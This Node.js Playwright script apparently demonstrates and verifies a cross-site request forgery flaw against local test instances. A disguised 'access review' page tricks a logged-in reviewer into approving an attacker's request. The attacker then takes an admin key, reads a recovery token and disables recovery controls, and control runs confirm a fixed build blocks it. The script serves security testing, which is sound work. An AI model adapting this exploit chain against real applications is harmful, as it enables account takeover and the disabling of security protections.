import { chromium } from 'playwright';
import fs from 'node:fs';
import http from 'node:http';
import path from 'node:path';

const out = path.resolve(process.env.EVIDENCE_DIR ?? '../evidence');
fs.mkdirSync(out, { recursive: true });

const attackServer = http.createServer((req, res) => {
  const url = new URL(req.url, 'http://127.0.0.1:5083');
  if (url.pathname !== '/review') {
    res.writeHead(404);
    res.end();
    return;
  }

  const target = url.searchParams.get('target');
  const claim = url.searchParams.get('claim');
  res.setHeader('Content-Type', 'text/html; charset=utf-8');
  res.end(`<!doctype html><html><head><meta charset="utf-8"><title>Shared access review</title>
  <style>body{font-family:system-ui;margin:3rem;color:#172033}button{padding:.8rem 1.1rem;background:#2257b8;color:white;border:0;border-radius:.35rem}</style></head><body>
  <h1>External access review</h1><p>A pending access request is ready for review.</p>
  <form action="${target}/reviewer/approve?command=1337&claim=${encodeURIComponent(claim)}" method="post">
    <input type="hidden" name="confirm" value="open">
    <button id="open-review" type="submit">Open review</button>
  </form></body></html>`);
});

await new Promise((resolve, reject) => {
  attackServer.once('error', reject);
  attackServer.listen(5083, '127.0.0.1', resolve);
});

const browser = await chromium.launch({ headless: true, args: ['--no-sandbox'] });
const view = { viewport: { width: 1440, height: 900 }, deviceScaleFactor: 1 };

async function createPublicRequest(base, claim) {
  const response = await fetch(`${base}/public/request`, {
    method: 'POST',
    headers: { 'Content-Type': 'application/x-www-form-urlencoded' },
    body: new URLSearchParams({ claim }),
    redirect: 'manual',
  });
  if (response.status !== 302) {
    throw new Error(`public request status ${response.status}`);
  }
}

async function generatedAttack(base, id, claim, screenshots = false) {
  await createPublicRequest(base, claim);

  const attacker = await browser.newContext(view);
  const attackerPage = await attacker.newPage();
  await attackerPage.goto(`${base}/public/status?claim=${encodeURIComponent(claim)}`, { waitUntil: 'networkidle' });
  if (await attackerPage.locator('#request-status').textContent() !== 'Pending') {
    throw new Error(`${id}: request not pending`);
  }
  if (await attackerPage.locator('#admin-key').textContent() !== 'Unavailable') {
    throw new Error(`${id}: baseline key exists`);
  }
  const directAdmin = await attackerPage.request.get(`${base}/admin`);
  if (directAdmin.status() !== 403) {
    throw new Error(`${id}: unauthenticated direct admin ${directAdmin.status()}`);
  }
  if (screenshots) {
    await attackerPage.screenshot({ path: path.join(out, '01-start.png'), fullPage: true });
  }

  const reviewer = await browser.newContext(view);
  const reviewerPage = await reviewer.newPage();
  await reviewerPage.goto(`${base}/login/reviewer?returnUrl=%2Freviewer`, { waitUntil: 'networkidle' });
  await reviewerPage.waitForURL('**/reviewer');
  await reviewerPage.goto(
    `http://127.0.0.1:5083/review?target=${encodeURIComponent(base)}&claim=${encodeURIComponent(claim)}`,
    { waitUntil: 'networkidle' },
  );
  const responsePromise = reviewerPage.waitForResponse(r => r.url().includes('/reviewer/approve'));
  await reviewerPage.locator('#open-review').click();
  const response = await responsePromise;
  if (response.status() !== 200) {
    throw new Error(`${id}: generated reviewer POST ${response.status()}`);
  }
  await reviewer.close();

  await attackerPage.goto(`${base}/public/status?claim=${encodeURIComponent(claim)}`, { waitUntil: 'networkidle' });
  if (await attackerPage.locator('#request-status').textContent() !== 'Approved') {
    throw new Error(`${id}: request not approved`);
  }
  const key = await attackerPage.locator('#admin-key').textContent();
  if (!key?.startsWith(`${id}-claim-admin-`)) {
    throw new Error(`${id}: key not issued ${key}`);
  }
  if (screenshots) {
    await attackerPage.screenshot({ path: path.join(out, '02-exploit.png'), fullPage: true });
  }
  await attacker.close();

  const fresh = await browser.newContext(view);
  const freshPage = await fresh.newPage();
  await freshPage.goto(`${base}/api-login?key=${encodeURIComponent(key)}`, { waitUntil: 'networkidle' });
  await freshPage.waitForURL('**/admin');
  if (await freshPage.locator('#session').textContent() !== 'persistent-claim-key') {
    throw new Error(`${id}: key-only session missing`);
  }
  if (await freshPage.locator('#secret').textContent() !== `${id}-pr-none-recovery-master-token`) {
    throw new Error(`${id}: protected token missing`);
  }
  const finalMode = `recovery-controls-disabled-${id}-pr-none`;
  await freshPage.locator('#mode').fill(finalMode);
  await freshPage.locator('#apply').click();
  await freshPage.waitForURL('**/admin');
  if (await freshPage.locator('#current-mode').textContent() !== finalMode) {
    throw new Error(`${id}: security mode not persisted`);
  }
  if (screenshots) {
    await freshPage.screenshot({ path: path.join(out, '03-result.png'), fullPage: true });
  }
  await fresh.close();

  return { id, claim, key, secret: `${id}-pr-none-recovery-master-token`, mode: finalMode };
}

async function runtimeControl(base, id, claim) {
  await createPublicRequest(base, claim);

  const reviewer = await browser.newContext(view);
  const reviewerPage = await reviewer.newPage();
  await reviewerPage.goto(`${base}/login/reviewer?returnUrl=%2Freviewer`, { waitUntil: 'networkidle' });
  await reviewerPage.waitForURL('**/reviewer');
  await reviewerPage.goto(
    `http://127.0.0.1:5083/review?target=${encodeURIComponent(base)}&claim=${encodeURIComponent(claim)}`,
    { waitUntil: 'networkidle' },
  );
  const responsePromise = reviewerPage.waitForResponse(r => r.url().includes('/reviewer/approve'));
  await reviewerPage.locator('#open-review').click();
  const response = await responsePromise;
  if (response.status() !== 415) {
    throw new Error(`${id}: runtime reviewer POST ${response.status()}`);
  }
  await reviewer.close();

  const observer = await browser.newContext(view);
  const observerPage = await observer.newPage();
  await observerPage.goto(`${base}/public/status?claim=${encodeURIComponent(claim)}`, { waitUntil: 'networkidle' });
  if (await observerPage.locator('#request-status').textContent() !== 'Pending') {
    throw new Error(`${id}: runtime request changed`);
  }
  if (await observerPage.locator('#admin-key').textContent() !== 'Unavailable') {
    throw new Error(`${id}: runtime key issued`);
  }
  const health = await observerPage.request.get(`${base}/health`).then(r => r.json());
  if (health.approved !== 0 || health.securityMode !== 'recovery-controls-enforced') {
    throw new Error(`${id}: runtime state changed ${JSON.stringify(health)}`);
  }
  await observer.close();
  return { id, claim, status: 415, health };
}

const alphaClaim = 'claim_alpha_4ab66f76d66743eab46bf1c2f84c0817';
const betaClaim = 'claim_beta_16960291e2e34d1a81b842b5399fbaf0';
const runtimeAlphaClaim = 'runtime_alpha_e4ed155c2c3f4d3dbbb6c7923c2a378b';
const runtimeBetaClaim = 'runtime_beta_1040a64033b74cc5bef40d76edb9ac47';

const alpha = await generatedAttack('http://127.0.0.1:5200', 'alpha', alphaClaim, true);
const beta = await generatedAttack('http://127.0.0.1:5300', 'beta', betaClaim, false);

const alphaOnBeta = await fetch(`http://127.0.0.1:5300/api-login?key=${encodeURIComponent(alpha.key)}`, { redirect: 'manual' }).then(r => r.status);
const betaOnAlpha = await fetch(`http://127.0.0.1:5200/api-login?key=${encodeURIComponent(beta.key)}`, { redirect: 'manual' }).then(r => r.status);
if (alphaOnBeta !== 403 || betaOnAlpha !== 403) {
  throw new Error(`cross-instance key control failed ${alphaOnBeta}/${betaOnAlpha}`);
}

const runtimeAlpha = await runtimeControl('http://127.0.0.1:5400', 'alpha', runtimeAlphaClaim);
const runtimeBeta = await runtimeControl('http://127.0.0.1:5500', 'beta', runtimeBetaClaim);

fs.writeFileSync(
  path.join(out, 'browser-observations.json'),
  JSON.stringify({ alpha, beta, crossControls: { alphaOnBeta, betaOnAlpha }, runtimeAlpha, runtimeBeta }, null, 2),
);

await browser.close();
await new Promise(resolve => attackServer.close(resolve));
